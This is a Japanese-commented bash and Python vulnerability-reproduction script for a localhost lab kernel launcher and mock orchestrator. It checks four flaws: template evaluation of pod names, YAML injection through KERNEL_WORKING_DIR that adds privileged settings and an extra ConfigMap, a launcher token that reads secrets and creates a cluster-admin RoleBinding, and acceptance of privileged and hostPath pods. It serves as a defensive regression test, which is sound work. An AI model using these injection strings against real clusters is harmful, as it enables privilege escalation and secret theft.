#!/usr/bin/env bash
# 修正前の構成で、4つの観点の欠陥が実際に起きることを確かめる（127.0.0.1 の演習環境専用）。
# OS コマンドを実行する式は使わない。層1は算術の式（無害な目印）が評価されるかだけを見る。
# 終了コード：4点すべてを再現できれば0。どれかを再現できなければ1（FAIL。修正後の構成では1になるのが正しい結果）。
# 判定できないとき（コマンドが無い・サービスが起動していない・接続の失敗・5xx の応答・管理者のトークンが合わない）は2（ERROR）。
# ただし、起動サービスが模擬オーケストレータの拒否を伝える 502（detail が orchestrator_rejected）は遮断の結果として扱う。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-26080}"
ORCH_PORT="${LAB_ORCH_PORT:-26081}"
BASE_URL="http://127.0.0.1:${PORT}"
ORCH_BASE="http://127.0.0.1:${ORCH_PORT}"
# docker-compose.yml と同じ既定値（シェル環境変数で差し替えた場合はその値）
LAUNCHER_TOKEN="${LAB_LAUNCHER_SA_TOKEN:-sa-launcher-demo-token-0001}"
ADMIN_TOKEN="${LAB_ADMIN_TOKEN:-lab-admin-demo-token-0001}"
export BASE_URL ORCH_BASE LAUNCHER_TOKEN ADMIN_TOKEN

for cmd in curl python3; do
  if ! command -v "$cmd" >/dev/null 2>&1; then
    echo "ERROR: required command not found: ${cmd}" >&2
    exit 2
  fi
done

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready, ${ORCH_BASE}/ready) ==="
ready_ok=0
for _ in $(seq 1 60); do
  r1="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  r2="$(curl -fsS -m 2 "${ORCH_BASE}/ready" 2>/dev/null || true)"
  if printf '%s' "$r1" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-kernel-launch-lab" and d.get("seed")=="kml-v1" else 1)' 2>/dev/null \
    && printf '%s' "$r2" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-orch-lab" and d.get("seed")=="orch-v1" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: the lab services did not become ready on ${BASE_URL} and ${ORCH_BASE} (not started, or another service on these ports?)" >&2
  exit 2
fi

python3 - <<'PY'
import json, os, secrets, sys, urllib.error, urllib.request

BASE = os.environ["BASE_URL"]
ORCH = os.environ["ORCH_BASE"]
LAUNCHER_TOKEN = os.environ["LAUNCHER_TOKEN"]
ADMIN_TOKEN = os.environ["ADMIN_TOKEN"]
SECRET_MARKER = "DEMO-ONLY-DB-PASSWORD-7d1e"
NONCE = secrets.token_hex(4)


def call(method, url, token=None, payload=None):
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    req = urllib.request.Request(url, data=data, method=method)
    if token is not None:
        req.add_header("Authorization", f"Bearer {token}")
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            raw, st = r.read().decode("utf-8"), r.status
    except urllib.error.HTTPError as e:
        raw, st = e.read().decode("utf-8"), e.code
    except (urllib.error.URLError, OSError) as e:
        error(f"connection error to {url}: {e}")
    try:
        body = json.loads(raw) if raw else None
    except ValueError:
        body = raw
    # 5xx は判定できない（2）。模擬オーケストレータの拒否を伝える 502（orchestrator_rejected）だけは遮断の結果として返す
    if st >= 500 and not (st == 502 and isinstance(body, dict) and body.get("detail") == "orchestrator_rejected"):
        error(f"HTTP {st} from {url}: {str(body)[:200]}")
    return st, body


def error(msg):
    # 判定できない（遮断・修正の結果と取り違えないよう、FAIL の 1 とは別の 2 で止める）
    print(f"ERROR: {msg}", file=sys.stderr)
    print("RESULT: undetermined (exit 2); the reproduction could not be judged", file=sys.stderr)
    sys.exit(2)


def fail(msg):
    print(f"FAIL: {msg}")
    print("RESULT: the vulnerability was NOT reproduced (expected on a fixed configuration)")
    sys.exit(1)


def launch(env):
    return call("POST", f"{BASE}/api/kernels", "tok_yamada", {"name": "python3", "env": env})


def audit_after(seq):
    st, body = call("GET", f"{ORCH}/lab/v1/audit?after={seq}", ADMIN_TOKEN)
    if st != 200 or not isinstance(body, dict):
        error(f"could not read the orchestrator audit with the admin token (HTTP {st}); check LAB_ADMIN_TOKEN")
    return body


def last_seq():
    return audit_after(10**9)["last_seq"]


print("=== [1] Layer 1: KERNEL_POD_NAME is evaluated as a template (arithmetic marker only) ===")
a, b = 100 + secrets.randbelow(900), 100 + secrets.randbelow(900)
st, k = launch({"KERNEL_POD_NAME": f"nb-{{{{ {a} * {b} }}}}-{NONCE}"})
evaluated = f"nb-{a * b}-{NONCE}"
if st != 201 or not isinstance(k, dict) or k.get("pod_name") != evaluated:
    fail(f"expected pod name {evaluated!r} (the expression {a} * {b} evaluated), got HTTP {st} {k}")
print(f"REPRODUCED Layer 1: KERNEL_POD_NAME 'nb-{{{{ {a} * {b} }}}}-…' became pod name {k['pod_name']!r}")

print("=== [2] Layer 2: KERNEL_* values are written into the manifest without YAML-aware escaping ===")
seq = last_seq()
inj_key = '/work"\n      securityContext:\n        privileged: true\n      x-lab-marker: "' + NONCE
st, k = launch({"KERNEL_WORKING_DIR": inj_key})
if st != 201:
    fail(f"expected the launch with an injected KERNEL_WORKING_DIR to succeed, got HTTP {st} {k}")
pods = [e for e in audit_after(seq)["items"] if e["verb"] == "create" and e["resource"] == "pods" and e["code"] == 201]
container = (pods[-1]["body"]["spec"]["containers"] or [{}])[0] if pods else {}
if container.get("securityContext", {}).get("privileged") is not True or container.get("x-lab-marker") != NONCE:
    fail(f"expected the submitted pod to contain injected keys, got container {container}")
print(f"REPRODUCED Layer 2a: the launcher submitted pod {pods[-1]['name']!r} with injected keys "
      f"securityContext.privileged=true and x-lab-marker (workingDir={container.get('workingDir')!r})")

seq = last_seq()
cm_name = f"lab-inj-{NONCE}"
inj_doc = ('/work"\n---\napiVersion: v1\nkind: ConfigMap\nmetadata:\n  name: ' + cm_name
           + '\n  namespace: lab-kernels\ndata:\n  marker: "' + NONCE)
st, k = launch({"KERNEL_WORKING_DIR": inj_doc})
kinds = [(e["resource"], e["name"]) for e in audit_after(seq)["items"] if e["verb"] == "create" and e["code"] == 201]
if st != 201 or ("configmaps", cm_name) not in kinds:
    fail(f"expected an extra ConfigMap document {cm_name!r} to be created, got HTTP {st} {kinds}")
print(f"REPRODUCED Layer 2b: one request created {len(kinds)} objects {kinds} (an extra document was injected)")

print("=== [3] Layer 3: the launcher's orchestrator token reaches secrets and rolebindings ===")
st, body = call("GET", f"{ORCH}/api/v1/namespaces/lab-system/secrets", LAUNCHER_TOKEN)
if st != 200 or SECRET_MARKER not in json.dumps(body):
    fail(f"expected the launcher token to read secrets in lab-system, got HTTP {st}")
print("REPRODUCED Layer 3a: launcher token read secrets in another namespace (lab-system/demo-db-credentials)")
st, body = call("GET", f"{ORCH}/api/v1/secrets", LAUNCHER_TOKEN)
if st != 200:
    fail(f"expected the launcher token to list secrets in all namespaces, got HTTP {st}")
print(f"REPRODUCED Layer 3b: launcher token listed {len(body.get('items', []))} secrets across all namespaces")
rb = {"kind": "RoleBinding", "metadata": {"name": f"lab-rb-{NONCE}"},
      "roleRef": {"kind": "ClusterRole", "name": "cluster-admin"}, "subjects": ["lab-viewer"]}
st, body = call("POST", f"{ORCH}/apis/rbac.authorization.k8s.io/v1/namespaces/lab-kernels/rolebindings", LAUNCHER_TOKEN, rb)
if st != 201:
    fail(f"expected the launcher token to create a rolebinding, got HTTP {st} {body}")
print("REPRODUCED Layer 3c: launcher token created a RoleBinding in lab-kernels")

print("=== [4] Layer 4: the kernel namespace accepts privileged and hostPath pods ===")
for label, spec in (
    ("privileged", {"containers": [{"name": "c", "image": "registry.example.invalid/lab/probe:demo",
                                    "securityContext": {"privileged": True}}]}),
    ("hostPath", {"containers": [{"name": "c", "image": "registry.example.invalid/lab/probe:demo"}],
                  "volumes": [{"name": "host", "hostPath": {"path": "/"}}]}),
):
    pod = {"apiVersion": "v1", "kind": "Pod", "metadata": {"name": f"lab-{label.lower()}-{NONCE}"}, "spec": spec}
    st, body = call("POST", f"{ORCH}/api/v1/namespaces/lab-kernels/pods", ADMIN_TOKEN, pod)
    if st != 201:
        fail(f"expected a {label} pod to be accepted in lab-kernels, got HTTP {st} {body}")
    print(f"REPRODUCED Layer 4: a {label} pod was accepted in lab-kernels (no Pod Security enforcement)")

print("ALL VULNERABILITY REPRODUCTION CHECKS PASSED")
PY
